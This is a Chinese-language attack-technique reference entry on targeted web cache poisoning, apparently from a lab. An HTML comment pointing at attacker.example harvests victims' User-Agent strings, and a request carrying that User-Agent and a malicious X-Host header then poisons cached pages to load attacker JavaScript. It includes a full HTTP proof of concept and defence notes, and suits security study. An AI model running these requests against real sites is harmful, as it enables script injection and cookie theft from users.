---
id: web-generic-cache-poisoning-targeted-ua-cache-key-harvest
title: UA 作为缓存键的定向缓存投毒：先用留言板 img 外带收集受害者 User-Agent，再用相同 UA 投毒 X-Host 引用的 tracking.js
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: web-cache-poisoning-targeted-user-agent-cache-key-harvest
aliases:
- 定向缓存投毒
- User-Agent 缓存键投毒
- Vary User-Agent 缓存投毒
- 留言板收集 UA
- X-Host 投毒
tags:
- web
- cache-poisoning
- targeted
- user-agent
- vary
- x-host
- reflected-xss
- cdn
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V818
  verified_at: '2026-11-15T14:20:00+08:00'
  notes: '已对照原文 2.4 与图片核对：Param Miner 发现 X-Host 反射进 //test.com/resources/js/tracking.js，响应 Vary: User-Agent；留言板允许 HTML，提交 <img src=.../tu> 后服务器日志取得受害者 UA（Mozilla/5.0 (X11; Linux x86_64) ... Chrome/101.0.4951.64），再用同 UA + X-Host 投毒并触发。dedup 均 related/new，dup-scan 无 pair。'
---

## 一句话结论

当响应带 `Vary: User-Agent`（UA 是缓存键的一部分）而 `X-Host` 等非缓存键仍影响响应时，直接投毒只会命中「与自己 UA 相同」的缓存条目；攻击者可先利用留言板/评论区允许 HTML 的特性插入 `<img src=//攻击者服务器/唯一标识>`，从访问日志中收集目标受害者的真实 UA，再用该 UA 重放带恶意 `X-Host` 的请求完成定向投毒，使受害者加载攻击者控制的 JS。

## 原理

- **`Vary: User-Agent` 的含义**：缓存层计算缓存键时把 User-Agent 纳入，UA 不同的请求即使 URL 相同也视为不同条目。因此攻击者用自己的 UA 投毒，正常用户的 UA 不同，不会命中缓存的恶意响应——必须知道受害者的 UA。
- **非缓存键 `X-Host`**：应用把 `X-Host` 的值拼进 `<script src="//<X-Host>/resources/js/tracking.js">`，该头不在缓存键中，是投毒入口。
- **UA 收集**：实验室留言板允许 HTML 且有受害者会查看；提交 `<img src="https://attacker.example/tu" />`，受害者浏览器渲染留言时自动请求攻击者服务器，访问日志里记录其完整 User-Agent（如 `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ...`）。
- **定向投毒**：用收集到的 UA 作为 `User-Agent` 头发送恶意请求（`X-Host: attacker.example`），缓存键（URL+该 UA）与受害者之后访问时完全一致，恶意响应被受害者命中。
- **为什么需要「针对性」**：若受害者群体 UA 集中（同一企业镜像、同一浏览器版本），收集一个样本 UA 往往可覆盖大量用户；这也是该手法被称为 targeted cache poisoning 的原因。

## 触发条件

- 缓存响应含 `Vary: User-Agent`（或缓存键显式包含 UA），且同时存在影响响应的非缓存键（如 X-Host）。
- 存在能让受害者触发外部请求的功能（留言板/评论/个人资料等允许 HTML，或任何可注入图片/链接的存储型入口）。
- 攻击者服务器可从受害者处访问，并能记录请求头。
- 受害者会访问被投毒的公共页面（主页/评论区页面）。

## 利用步骤

1. Param Miner 猜头，发现 `X-Host` 被用于生成 `tracking.js` 的地址；检查响应头看到 `Vary: User-Agent`，确认 UA 参与缓存键。
2. 在允许 HTML 的留言板提交 `<img src="https://attacker.example/tu" />`（或用唯一路径区分目标），等待受害者查看留言。
3. 在攻击者服务器访问日志中提取受害者的 User-Agent。
4. 用该 UA + 恶意 `X-Host` 对受害者会访问的页面发起投毒请求（X-Host 指向攻击者服务器，服务器上提供 `alert(document.cookie)` 的 tracking.js），确认 `X-Cache: miss` 后再次请求为 `hit`。
5. 受害者（携带相同 UA）访问该页面时命中被投毒的缓存，加载攻击者 JS。

## PoC

```http
# 1) 留言板注入（收集 UA）
POST /post/comment HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

comment=<img src="https://attacker.example/tu" />&name=xiao&email=x@example.com&website=https://example.com

# 2) 攻击者服务器日志中出现受害者 UA：
# 172.31.31.243 ... "GET /tu HTTP/1.1" 404 "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ... Chrome/101.0.4951.64 Safari/537.36"

# 3) 用受害者 UA 定向投毒
GET / HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ... Chrome/101.0.4951.64 Safari/537.36
X-Host: attacker.example

# 响应：<script src="//attacker.example/resources/js/tracking.js">
```

## 变体与关联

- 若缓存键包含其他「受害者可被识别」的维度（语言 Accept-Language、设备标识等），同样可先收集再定向投毒。
- 基础的非缓存键投毒见 [[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]；多标头重定向版本见 [[web-generic-cache-poisoning-multi-header-scheme-host-redirect-js]]。
- 留言板的 HTML 允许本身也是存储型 XSS 面，可与本链互相替代或组合。

## 检测与防御

- 缓存层：尽量不要把 UA 作为唯一补丁；把真正影响响应的输入全部纳入缓存键；对 `Vary` 组合过多导致的缓存放大做限制。
- 应用层：禁止用户生成内容中的外部资源引用（CSP `img-src`/`script-src` 白名单、HTML 净化）；不信任 X-Host 等头生成脚本地址。
- 检测：留言板出现指向外部主机的 img/链接；同一 URL 短时间内出现 UA 与访问日志中受害者一致的可疑投毒请求（携带 X-Host/XFH 等自定义头）。
